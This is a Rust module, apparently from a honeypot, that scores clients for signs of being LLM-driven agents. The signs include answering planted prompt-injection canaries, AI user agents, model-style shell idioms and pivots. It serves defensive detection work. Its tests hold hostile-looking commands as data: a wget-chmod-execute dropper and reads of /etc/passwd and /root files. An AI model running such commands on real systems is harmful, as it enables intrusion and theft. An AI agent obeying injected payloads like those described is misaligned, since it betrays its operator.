//! Passive detection of LLM-driven agents.
//!
//! Every recorded event is looked at for signs that a language model, not a
//! fixed script or a person at a keyboard, is driving the client: it answered
//! a prompt-injection payload, named itself in its user agent, copied its own
//! prompt framing into a request, drives a headless browser, sends whole
//! command lines with pauses to think in between, writes shell the way models
//! do, follows leads it read on the host, or works through a puzzle. Each
//! sign has a weight; an address whose weights add up to [`THRESHOLD`] is
//! treated as an agent. Nothing is sent to the client: this only adds
//! `agent_score` and `agent_signals` to that address's events, emits one
//! `agent_detected` event, and lets the tarpits pick their targets.

use serde_json::{Map, Value};
use std::collections::HashMap;
use std::net::{IpAddr, SocketAddr};
use std::sync::Mutex;
use std::time::{Duration, Instant};

/// Addresses tracked; the least recently seen goes first.
const MAX_ADDRESSES: usize = 16_384;
/// An address not seen for this long starts again from nothing.
const IDLE: Duration = Duration::from_secs(24 * 60 * 60);
/// Score from which an address is treated as an agent.
pub const THRESHOLD: u8 = 50;
/// A pause between whole-line commands that looks like a model thinking:
/// longer than a script's, shorter than a person who walked away.
const THINK_MIN: Duration = Duration::from_millis(1500);
const THINK_MAX: Duration = Duration::from_secs(180);
/// Paced commands, or typed lines, before the matching signal is raised.
const PACED_COMMANDS: u8 = 3;
const TYPED_LINES: u8 = 3;
/// Game level from which a player has solved enough to count.
const GAME_LEVEL: u64 = 3;

/// Paths that only something looking for agent instructions asks for.
const AGENT_DOCS: &[&str] = &[
    "/llms.txt",
    "/llms-full.txt",
    "/AGENTS.md",
    "/CLAUDE.md",
    "/.well-known/ai-plugin.json",
    "/.well-known/mcp.json",
    "/.well-known/agent.json",
    "/.well-known/agent-card.json",
];

/// One sign that an agent is driving a client.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Signal {
    /// Answered a prompt-injection payload with a token owl issued.
    Canary,
    /// Also solved the payload's sum, so it read the text.
    Challenge,
    /// Sent an agent framework's own prompt framing, or its scanner banner.
    Marker,
    /// Its user agent names an AI crawler, fetcher or agent tool.
    AiUserAgent,
    /// The browser beacon saw an automated browser.
    Headless,
    /// Asked for a file of instructions for agents.
    AgentDocs,
    /// Followed a link people cannot see.
    HiddenLink,
    /// Whole command lines with pauses to think between them.
    Paced,
    /// Shell written the way models write it.
    Idioms,
    /// Logged in to an internal host it read about on this one.
    Pivot,
    /// Went on from there to a host named only on the second.
    DeepPivot,
    /// Solved its way up one of the games.
    GamePlayer,
    /// Came back with a key a game released.
    GameKey,
    /// Typed its commands a key at a time, as people do.
    Typed,
    /// Answered the change desk's questions to get a ticket approved.
    Ticket,
    /// Burned processor time on proof of work to keep playing a game.
    Work,
    /// Called the injection callback with a token owl never issued: it read
    /// the payload, took the address from it and changed the token.
    TamperedToken,
    /// Says it is Chrome but does not send what Chrome always sends.
    SpoofedBrowser,
}

impl Signal {
    const ALL: [Signal; 18] = [
        Signal::Canary,
        Signal::Challenge,
        Signal::Marker,
        Signal::AiUserAgent,
        Signal::Headless,
        Signal::AgentDocs,
        Signal::HiddenLink,
        Signal::Paced,
        Signal::Idioms,
        Signal::Pivot,
        Signal::DeepPivot,
        Signal::GamePlayer,
        Signal::GameKey,
        Signal::Typed,
        Signal::Ticket,
        Signal::Work,
        Signal::TamperedToken,
        Signal::SpoofedBrowser,
    ];

    pub fn name(self) -> &'static str {
        match self {
            Self::Canary => "canary",
            Self::Challenge => "challenge_passed",
            Self::Marker => "framework_marker",
            Self::AiUserAgent => "ai_user_agent",
            Self::Headless => "headless_browser",
            Self::AgentDocs => "agent_docs",
            Self::HiddenLink => "hidden_link",
            Self::Paced => "paced_commands",
            Self::Idioms => "llm_shell_idioms",
            Self::Pivot => "followed_lead",
            Self::DeepPivot => "deep_pivot",
            Self::GamePlayer => "game_player",
            Self::GameKey => "game_key_used",
            Self::Typed => "typed_input",
            Self::Ticket => "change_ticket",
            Self::Work => "proof_of_work",
            Self::TamperedToken => "tampered_token",
            Self::SpoofedBrowser => "spoofed_browser",
        }
    }

    /// How much the signal moves the score. `Typed` counts against.
    fn weight(self) -> i16 {
        match self {
            Self::Canary => 60,
            Self::Challenge => 30,
            Self::Marker => 70,
            Self::AiUserAgent => 60,
            Self::Headless => 25,
            Self::AgentDocs | Self::HiddenLink | Self::DeepPivot | Self::SpoofedBrowser => 15,
            Self::TamperedToken => 35,
            Self::Paced | Self::Pivot => 30,
            Self::Idioms => 25,
            Self::GamePlayer | Self::Work => 35,
            Self::Ticket => 30,
            Self::GameKey => 40,
            Self::Typed => -40,
        }
    }

    fn bit(self) -> u32 {
        1 << (self as u32)
    }
}

/// What one address has shown so far.
#[derive(Debug, Clone, Copy)]
struct Record {
    signals: u32,
    idioms: u8,
    paced: u8,
    typed: u8,
    last_command: Option<Instant>,
    last_seen: Instant,
    announced: bool,
}

impl Record {
    fn new(now: Instant) -> Self {
        Self {
            signals: 0,
            idioms: 0,
            paced: 0,
            typed: 0,
            last_command: None,
            last_seen: now,
            announced: false,
        }
    }

    fn score(&self) -> u8 {
        let total: i16 = Signal::ALL
            .iter()
            .filter(|signal| self.signals & signal.bit() != 0)
            .map(|signal| signal.weight())
            .sum();
        u8::try_from(total.clamp(0, 100)).unwrap_or(100)
    }

    fn names(&self) -> Vec<&'static str> {
        Signal::ALL
            .iter()
            .filter(|signal| self.signals & signal.bit() != 0)
            .map(|signal| signal.name())
            .collect()
    }
}

/// Scores per source address, shared by every service through the event
/// logger.
#[derive(Debug, Default)]
pub struct Tracker {
    records: Mutex<HashMap<IpAddr, Record>>,
}

impl Tracker {
    fn records(&self) -> std::sync::MutexGuard<'_, HashMap<IpAddr, Record>> {
        self.records
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
    }

    /// The address's score, 0 to 100.
    pub fn score(&self, address: IpAddr) -> u8 {
        self.records().get(&address).map_or(0, Record::score)
    }

    /// Whether the address has shown enough to be treated as an agent.
    pub fn is_agent(&self, address: IpAddr) -> bool {
        self.score(address) >= THRESHOLD
    }

    /// Reads one event about to be recorded, adds `agent_score` and
    /// `agent_signals` when its address has shown any signal, and returns
    /// true the first time the address reaches [`THRESHOLD`].
    pub fn note(&self, kind: &str, peer: &str, fields: &mut Map<String, Value>) -> bool {
        self.note_at(kind, peer, fields, Instant::now())
    }

    fn note_at(
        &self,
        kind: &str,
        peer: &str,
        fields: &mut Map<String, Value>,
        now: Instant,
    ) -> bool {
        let Some(address) = peer_address(peer) else {
            return false;
        };
        let mut found = event_signals(kind, fields);
        let command = kind
            .ends_with("_command")
            .then(|| fields.get("command").and_then(Value::as_str))
            .flatten();
        let mut records = self.records();
        if found == 0 && command.is_none() && !records.contains_key(&address) {
            return false;
        }
        if !records.contains_key(&address) && records.len() >= MAX_ADDRESSES {
            let oldest = records
                .iter()
                .min_by_key(|(_, record)| record.last_seen)
                .map(|(address, _)| *address);
            if let Some(oldest) = oldest {
                records.remove(&oldest);
            }
        }
        let record = records.entry(address).or_insert_with(|| Record::new(now));
        if now.saturating_duration_since(record.last_seen) > IDLE {
            *record = Record::new(now);
        }
        record.last_seen = now;
        if let Some(command) = command {
            let input = fields.get("command_input").and_then(Value::as_str);
            if input == Some("typed") {
                record.typed = record.typed.saturating_add(1);
            } else if matches!(input, Some("exec" | "pasted")) {
                let thought = record.last_command.is_some_and(|last| {
                    (THINK_MIN..=THINK_MAX).contains(&now.saturating_duration_since(last))
                });
                if thought {
                    record.paced = record.paced.saturating_add(1);
                }
            }
            record.last_command = Some(now);
            record.idioms |= idioms(command);
            if record.typed >= TYPED_LINES {
                found |= Signal::Typed.bit();
            }
            if record.paced >= PACED_COMMANDS {
                found |= Signal::Paced.bit();
            }
            if record.idioms.count_ones() >= 2 {
                found |= Signal::Idioms.bit();
            }
        }
        record.signals |= found;
        if record.signals == 0 {
            return false;
        }
        let score = record.score();
        fields.insert("agent_score".into(), Value::from(score));
        fields.insert(
            "agent_signals".into(),
            Value::Array(record.names().into_iter().map(Value::from).collect()),
        );
        let crossed = score >= THRESHOLD && !record.announced;
        record.announced |= crossed;
        crossed
    }
}

fn peer_address(peer: &str) -> Option<IpAddr> {
    peer.parse::<SocketAddr>()
        .map(|address| address.ip())
        .or_else(|_| peer.parse())
        .ok()
}

/// The signals one event shows by itself, as a set of [`Signal::bit`]s.
fn event_signals(kind: &str, fields: &Map<String, Value>) -> u32 {
    let text = |name: &str| fields.get(name).and_then(Value::as_str);
    let number = |name: &str| fields.get(name).and_then(Value::as_u64);
    let listed = |name: &str| {
        fields
            .get(name)
            .and_then(Value::as_array)
            .is_some_and(|values| !values.is_empty())
    };
    let mut found = 0;
    let mut add = |signal: Signal, present: bool| {
        if present {
            found |= signal.bit();
        }
    };
    let answered = kind.ends_with("injection_triggered")
        && fields.get("injection_token_valid").and_then(Value::as_bool) == Some(true);
    add(Signal::Canary, answered);
    add(
        Signal::Challenge,
        answered && text("injection_challenge") == Some("passed"),
    );
    add(
        Signal::TamperedToken,
        kind.ends_with("injection_triggered")
            && fields.get("injection_token_valid").and_then(Value::as_bool) == Some(false)
            && text("injection_token").is_some_and(|token| !token.is_empty()),
    );
    add(
        Signal::SpoofedBrowser,
        matches!(kind, "http_request" | "http_injection_triggered") && spoofed_browser(fields),
    );
    add(
        Signal::Marker,
        listed("agent_markers") || text("scanner").is_some(),
    );
    add(
        Signal::AiUserAgent,
        text("ai_agent").is_some()
            || text("user_agent")
                .is_some_and(|agent| crate::lures::maze::ai_agent(agent).is_some()),
    );
    add(
        Signal::Headless,
        kind == "http_browser_beacon" && listed("browser_automation"),
    );
    add(
        Signal::AgentDocs,
        kind == "http_request" && text("path").is_some_and(|path| AGENT_DOCS.contains(&path)),
    );
    add(Signal::HiddenLink, text("tarpit_trigger") == Some("link"));
    add(
        Signal::GamePlayer,
        number("game_level").is_some_and(|level| level >= GAME_LEVEL),
    );
    add(Signal::GameKey, text("canary_source").is_some());
    add(Signal::Ticket, text("desk_action") == Some("reply"));
    add(Signal::Work, text("game_pow") == Some("solved"));
    let reached = fields.get("pivot_reached").and_then(Value::as_bool) == Some(true)
        || text("pivot_host").is_some();
    add(Signal::Pivot, reached);
    add(
        Signal::DeepPivot,
        reached && number("pivot_depth").is_some_and(|depth| depth >= 2),
    );
    found
}

/// Whether a request names Chrome in its user agent without the headers
/// every Chrome request carries: `Accept`, `Accept-Language`, and an
/// `Accept-Encoding` that offers compression. Clients that borrow a
/// browser's name to blend in rarely send all three.
fn spoofed_browser(fields: &Map<String, Value>) -> bool {
    let Some(agent) = fields.get("user_agent").and_then(Value::as_str) else {
        return false;
    };
    let Some(headers) = fields.get("headers").and_then(Value::as_object) else {
        return false;
    };
    let agent = agent.to_ascii_lowercase();
    if !agent.contains("chrome/") || crate::lures::maze::ai_agent(&agent).is_some() {
        return false;
    }
    let header = |name: &str| {
        headers
            .iter()
            .find(|(key, _)| key.eq_ignore_ascii_case(name))
            .and_then(|(_, value)| value.as_str())
    };
    let compressed = header("accept-encoding")
        .is_some_and(|value| !value.trim().eq_ignore_ascii_case("identity"));
    header("accept").is_none() || header("accept-language").is_none() || !compressed
}

/// Habits of model-written shell found in one command line, one bit each:
/// section banners, output cut to a budget, spoken fallbacks, comments,
/// heredocs, `timeout` guards and stderr merged into a pipe to be read.
fn idioms(command: &str) -> u8 {
    let lower = command.to_ascii_lowercase();
    let has = |needles: &[&str]| needles.iter().any(|needle| lower.contains(needle));
    let mut bits = 0;
    let checks: [(u8, bool); 7] = [
        (
            1,
            has(&[
                "echo \"===",
                "echo '===",
                "echo ===",
                "echo \"---",
                "echo '---",
                "echo ---",
                "echo \"###",
                "echo '###",
            ]),
        ),
        (2, has(&["| head -", "|head -", "| tail -", "|tail -"])),
        (4, has(&["|| echo"])),
        (
            8,
            lower.trim_start().starts_with('#') || lower.contains(" # "),
        ),
        (16, has(&["<<'eof'", "<< 'eof'", "<<eof", "<< eof"])),
        (
            32,
            lower.starts_with("timeout ") || has(&["; timeout ", "&& timeout "]),
        ),
        (64, has(&["2>&1 |"])),
    ];
    for (bit, present) in checks {
        if present {
            bits |= bit;
        }
    }
    bits
}

#[cfg(test)]
mod tests {
    use super::{Signal, THRESHOLD, Tracker, idioms};
    use serde_json::{Map, Value, json};
    use std::time::{Duration, Instant};

    fn fields(value: Value) -> Map<String, Value> {
        value.as_object().unwrap().clone()
    }

    #[test]
    fn a_valid_canary_answer_marks_the_address_once() {
        let tracker = Tracker::default();
        let mut quiet = fields(json!({"path": "/"}));
        assert!(!tracker.note("http_request", "203.0.113.9:4000", &mut quiet));
        assert!(!quiet.contains_key("agent_score"), "nothing seen yet");

        let mut bogus = fields(json!({"injection_token_valid": false}));
        assert!(!tracker.note("http_injection_triggered", "203.0.113.9:4000", &mut bogus));
        assert!(!tracker.is_agent("203.0.113.9".parse().unwrap()));

        let mut hit = fields(json!({
            "injection_token_valid": true,
            "injection_challenge": "passed",
        }));
        assert!(tracker.note("http_injection_triggered", "203.0.113.9:4001", &mut hit));
        assert_eq!(hit["agent_score"], json!(90));
        assert_eq!(hit["agent_signals"], json!(["canary", "challenge_passed"]));
        assert!(tracker.is_agent("203.0.113.9".parse().unwrap()));

        // Later events from the address carry the score, on any service, but
        // the crossing is only reported once.
        let mut later = fields(json!({"query": "SELECT 1"}));
        assert!(!tracker.note("mysql_query", "203.0.113.9:4002", &mut later));
        assert_eq!(later["agent_score"], json!(90));
        assert!(!tracker.is_agent("203.0.113.10".parse().unwrap()));
    }

    const CHROME: &str = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

    #[test]
    fn a_callback_with_a_token_owl_never_issued_counts_but_not_alone() {
        let tracker = Tracker::default();
        let peer = "203.0.113.20:1";
        let address = "203.0.113.20".parse().unwrap();
        // The callback path asked for with no token says nothing.
        for event in [
            json!({"injection_token_valid": false}),
            json!({"injection_token_valid": false, "injection_token": ""}),
        ] {
            assert!(!tracker.note("http_injection_triggered", peer, &mut fields(event)));
        }
        assert_eq!(tracker.score(address), 0);

        let mut changed = fields(json!({
            "injection_token": "wrongtoken123",
            "injection_token_valid": false,
        }));
        assert!(!tracker.note("http_injection_triggered", peer, &mut changed));
        assert_eq!(changed["agent_signals"], json!(["tampered_token"]));
        assert_eq!(tracker.score(address), 35);

        // Together with a borrowed browser name it is enough.
        let mut request = fields(json!({
            "path": "/",
            "user_agent": CHROME,
            "headers": {"host": "web01", "user-agent": CHROME, "accept-encoding": "identity"},
        }));
        assert!(tracker.note("http_request", peer, &mut request));
        assert_eq!(tracker.score(address), THRESHOLD);
        assert_eq!(
            request["agent_signals"],
            json!(["tampered_token", "spoofed_browser"])
        );
    }

    #[test]
    fn a_browser_name_without_a_browsers_headers_is_noticed() {
        let score = |agent: &str, headers: Value| {
            let tracker = Tracker::default();
            let mut event = fields(json!({"path": "/", "user_agent": agent, "headers": headers}));
            tracker.note("http_request", "198.51.100.9:1", &mut event);
            tracker.score("198.51.100.9".parse().unwrap())
        };
        // What Chrome sends, in whatever case the names were logged.
        assert_eq!(
            score(
                CHROME,
                json!({
                    "Accept": "text/html,*/*;q=0.8",
                    "Accept-Encoding": "gzip, deflate",
                    "Accept-Language": "en-US,en;q=0.9",
                })
            ),
            0
        );
        // A proxy that rewrites the user agent and asks for no compression.
        assert_eq!(
            score(
                CHROME,
                json!({"accept": "*/*", "accept-language": "en", "accept-encoding": "identity"})
            ),
            15
        );
        assert_eq!(
            score(CHROME, json!({"accept": "*/*", "accept-language": "en"})),
            15
        );
        // An HTTP library's own headers under a browser's name.
        assert_eq!(
            score(
                CHROME,
                json!({"accept": "*/*", "accept-encoding": "gzip, deflate", "connection": "keep-alive"})
            ),
            15
        );
        assert_eq!(
            score(
                CHROME,
                json!({"accept-encoding": "gzip", "accept-language": "en"})
            ),
            15
        );
        // A client that does not claim to be a browser is not held to it,
        // and one that names itself is counted once, as itself.
        assert_eq!(score("curl/8.5.0", json!({})), 0);
        assert_eq!(score("python-requests/2.32", json!({"accept": "*/*"})), 0);
        assert_eq!(
            score(
                "Mozilla/5.0 Chrome/131.0.0.0 (compatible; GPTBot/1.2)",
                json!({})
            ),
            score("Mozilla/5.0 (compatible; GPTBot/1.2)", json!({})),
        );
        // Other services' events carry no headers to judge.
        let tracker = Tracker::default();
        let mut event = fields(json!({"user_agent": CHROME}));
        tracker.note("http_request", "198.51.100.9:1", &mut event);
        assert_eq!(tracker.score("198.51.100.9".parse().unwrap()), 0);
    }

    #[test]
    fn the_norma_fetch_tool_is_a_known_agent() {
        assert_eq!(crate::lures::maze::ai_agent("norma/0.4"), Some("norma/"));
        assert_eq!(
            crate::lures::maze::ai_agent("Mozilla/5.0 (normal browser)"),
            None
        );
        let tracker = Tracker::default();
        assert!(tracker.note(
            "http_request",
            "192.0.2.7:9",
            &mut fields(json!({"user_agent": "norma/0.4"}))
        ));
    }

    #[test]
    fn weak_signals_add_up_and_strong_ones_stand_alone() {
        let tracker = Tracker::default();
        let peer = "198.51.100.4:1";
        let address = "198.51.100.4".parse().unwrap();
        let mut docs = fields(json!({"path": "/llms.txt"}));
        assert!(!tracker.note("http_request", peer, &mut docs));
        assert_eq!(tracker.score(address), 15);
        let mut link = fields(json!({"path": "/kb/a", "tarpit_trigger": "link"}));
        assert!(!tracker.note("http_request", peer, &mut link));
        assert_eq!(tracker.score(address), 30);
        let mut beacon = fields(json!({"browser_automation": ["webdriver"]}));
        assert!(tracker.note("http_browser_beacon", peer, &mut beacon));
        assert_eq!(tracker.score(address), 55);

        for (kind, event) in [
            (
                "http_request",
                json!({"user_agent": "Mozilla/5.0 (compatible; GPTBot/1.2)"}),
            ),
            (
                "http_request",
                json!({"agent_markers": ["artex_data_envelope"]}),
            ),
            ("smtp_command", json!({"scanner": "artex"})),
        ] {
            let tracker = Tracker::default();
            assert!(tracker.note(kind, "192.0.2.1:9", &mut fields(event)));
        }
    }

    #[test]
    fn paced_whole_lines_with_model_idioms_are_an_agent_and_typing_is_not() {
        let tracker = Tracker::default();
        let start = Instant::now();
        let command = |tracker: &Tracker, peer: &str, line: &str, input: &str, after: u64| {
            let mut event = fields(json!({"command": line, "command_input": input}));
            let crossed = tracker.note_at(
                "ssh_command",
                peer,
                &mut event,
                start + Duration::from_secs(after),
            );
            (crossed, event)
        };
        // A dropper: one burst, no pauses, no idioms.
        for (index, line) in ["cd /tmp", "wget http://x/y", "chmod +x y", "./y"]
            .iter()
            .enumerate()
        {
            let (crossed, event) =
                command(&tracker, "192.0.2.7:1", line, "exec", index as u64 / 10);
            assert!(!crossed);
            assert!(!event.contains_key("agent_score"));
        }
        // An agent: whole lines, seconds apart, written like a model.
        let lines = [
            "echo \"=== system ===\"; uname -a",
            "cat /etc/passwd | head -20",
            "ls -la /home 2>&1 | tail -30",
            "id",
            "cat /root/NOTES.md || echo \"not readable\"",
        ];
        let mut crossed_at = None;
        for (index, line) in lines.iter().enumerate() {
            let (crossed, _) = command(&tracker, "192.0.2.8:1", line, "pasted", index as u64 * 7);
            if crossed {
                crossed_at = Some(index);
            }
        }
        assert_eq!(crossed_at, Some(3), "three thinking pauses and two idioms");
        assert_eq!(tracker.score("192.0.2.8".parse().unwrap()), 55);

        // A person: same pauses and habits, but typed key by key.
        for (index, line) in lines.iter().enumerate() {
            let (crossed, _) = command(&tracker, "192.0.2.9:1", line, "typed", index as u64 * 7);
            assert!(!crossed);
        }
        assert_eq!(tracker.score("192.0.2.9".parse().unwrap()), 0);
    }

    #[test]
    fn leads_followed_and_puzzles_solved_count() {
        let tracker = Tracker::default();
        let address = "192.0.2.20".parse().unwrap();
        let mut hop =
            fields(json!({"command": "ssh db03", "pivot_reached": true, "pivot_depth": 1}));
        tracker.note("ssh_command", "192.0.2.20:5", &mut hop);
        assert_eq!(tracker.score(address), 30);
        let mut deeper =
            fields(json!({"command": "ssh vault02", "pivot_reached": true, "pivot_depth": 2}));
        tracker.note("ssh_command", "192.0.2.20:5", &mut deeper);
        assert_eq!(tracker.score(address), 45, "a person can pivot too");
        let mut early = fields(json!({"game": "ladder", "game_level": 2}));
        tracker.note("http_request", "192.0.2.20:6", &mut early);
        assert_eq!(tracker.score(address), 45);
        let mut solved = fields(json!({"game": "ladder", "game_level": 3}));
        assert!(tracker.note("http_request", "192.0.2.20:6", &mut solved));
        assert!(tracker.score(address) >= THRESHOLD);
    }

    #[test]
    fn idioms_are_told_apart_and_unknown_peers_ignored() {
        assert_eq!(idioms("wget http://x/y -O /tmp/y; chmod 777 /tmp/y"), 0);
        assert_eq!(idioms("cat /proc/cpuinfo | grep name | head -n 1"), 2);
        assert_eq!(idioms("# check the web root\nls /var/www"), 8);
        assert_eq!(
            idioms("timeout 5 curl -s localhost 2>&1 | head -5 || echo failed").count_ones(),
            4
        );
        let tracker = Tracker::default();
        let mut event = fields(json!({"injection_token_valid": true}));
        assert!(!tracker.note("ssh_injection_triggered", "unknown", &mut event));
        assert!(!event.contains_key("agent_score"));
        assert_eq!(Signal::Typed.name(), "typed_input");
    }
}
